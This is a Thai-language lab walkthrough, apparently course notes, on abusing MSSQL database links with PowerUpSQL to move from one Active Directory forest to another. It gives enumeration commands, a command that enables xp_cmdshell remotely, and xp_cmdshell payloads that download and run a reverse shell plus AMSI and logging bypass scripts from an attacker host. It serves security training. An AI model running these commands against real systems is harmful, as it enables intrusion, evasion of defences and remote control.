	 # Cross Trust Attack กลุ่มที่ 3 — MSSQL Database Links

---

## ก่อนอื่นต้องเข้าใจ Database Links ก่อนครับ

---

## Database Links คืออะไร?

เปรียบเหมือน **ท่อต่อระหว่างฐานข้อมูล** ครับ

```
บริษัทมี SQL Server หลายตัว
แต่ละตัวต้องการดึงข้อมูลจากกันและกัน
→ Admin สร้าง Link เชื่อมระหว่าง Server
→ Server A ถามข้อมูลจาก Server B ได้เลย
   โดยไม่ต้อง Login ใหม่
```

---

## ทำไมมันอันตราย?

```
Database Links ทำงานข้าม Forest ได้ครับ!
→ dcorp-mssql (dollarcorp) 
  เชื่อมกับ eu-sql (eurocorp)
→ ถ้าเราเข้า dcorp-mssql ได้
  → วิ่งคำสั่งไปถึง eu-sql ได้เลย
  → ข้าม Forest โดยไม่ต้องสนใจ Trust เลย!
```

---

## เส้นทางในแล็บนี้

```
Student VM
    ↓
dcorp-mssql (dollarcorp)
    ↓ Database Link
dcorp-sql1 (dollarcorp)
    ↓ Database Link
eu-sql (eurocorp)  ← เป้าหมายสุดท้าย!
```

---

## เครื่องมือที่ใช้

```
PowerUpSQL → ใช้โจมตี MSSQL ทั้งหมดครับ
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — หา SQL Server ในระบบ**

```powershell
Get-SQLInstanceDomain
```

→ หาว่ามี SQL Server อะไรบ้างใน Domain

---

**ขั้นที่ 2 — เช็คว่าเข้าได้ไหม**

```powershell
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -Verbose
```

→ เช็คว่า SQL Server ไหนเราเชื่อมต่อได้บ้าง

---

**ขั้นที่ 3 — หา Database Links ทั้งหมด**

```powershell
Get-SQLServerLink -Instance dcorp-mssql -Verbose
```
 
→ ดูว่า dcorp-mssql เชื่อมกับ Server ไหนบ้าง

---

**ขั้นที่ 4 — ไล่หา Links ทั้งสาย**

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql -Verbose
```

→ ไล่หา Links ทั้งหมดแบบ Chain ครับ → จะเห็นว่า dcorp-mssql → dcorp-sql1 → eu-sql

---

**ขั้นที่ 5 — รันคำสั่งบน eu-sql**

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql -Query "exec master..xp_cmdshell 'whoami'" -QueryTarget eu-sql
```

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql.dollarcorp.moneycorp.local  -Query "exec master..xp_cmdshell 'set username'"
```

→ รันคำสั่งบน eu-sql โดยตรงเลยครับ!

---

**ขั้นที่ 6 — เปิด xp_cmdshell ถ้ายังไม่เปิด**

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql -Query "EXECUTE('sp_configure ''xp_cmdshell'',1;reconfigure;') AT ""EU-SQL39.EU.EUROCORP.LOCAL""" -QueryTarget eu-sql39
```

→ xp_cmdshell คือ Feature ที่ให้รัน OS Command จาก SQL ได้ครับ

---

**ขั้นที่ 7 — ยิง Reverse Shell กลับมา**

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql -Query "exec master..xp_cmdshell 'powershell -c iex (iwr http://172.16.100.X/Invoke-PowerShellTcp.ps1 -UseBasicParsing)'" -QueryTarget eu-sql39
```

```powershell
 Get-SQLServerLinkCrawl -Instance dcorp-mssql -Query 'exec master..xp_cmdshell ''powershell -c "iex (iwr -UseBasicParsing http://172.16.100.68/sbloggingbypass.txt);iex (iwr -UseBasicParsing http://172.16.100.68/Amsi-Byp.txt);iex (iwr -UseBasicParsing http://172.16.100.68/Invoke-PowerShellTcpEx.ps1)"''' -QueryTarget eu-sql39
```

→ ได้ Shell บน eu-sql ใน eurocorp Forest เลยครับ!

---

## สรุป Flow การโจมตี

```
หา SQL Server ในระบบ
        ↓
เชื่อมต่อ dcorp-mssql
        ↓
ไล่หา Database Links ทั้งสาย
        ↓
เจอ eu-sql ใน eurocorp
        ↓
รันคำสั่งผ่าน Links
        ↓
ได้ Reverse Shell บน eu-sql!
```

---

## เงื่อนไขที่ต้องมี

```
1. มี Domain User ทั่วไปก็พอครับ
   (ไม่ต้องเป็น DA!)
2. SQL Server ต้องมี Database Links เชื่อมกัน
3. xp_cmdshell ต้องเปิดอยู่ หรือ
   rpcout เปิดอยู่เพื่อ enable xp_cmdshell ได้
```

---

## ทำไมอันตรายมาก?

```
กลุ่มที่ 1 → ต้องมี DA ก่อน
กลุ่มที่ 2 → ต้องมี DA ก่อน

กลุ่มที่ 3 → Domain User ทั่วไปก็โจมตีได้!
              และข้าม Forest ได้โดยตรงเลย
              โดยไม่สนใจ Trust เลยแม้แต่น้อย!
```

---

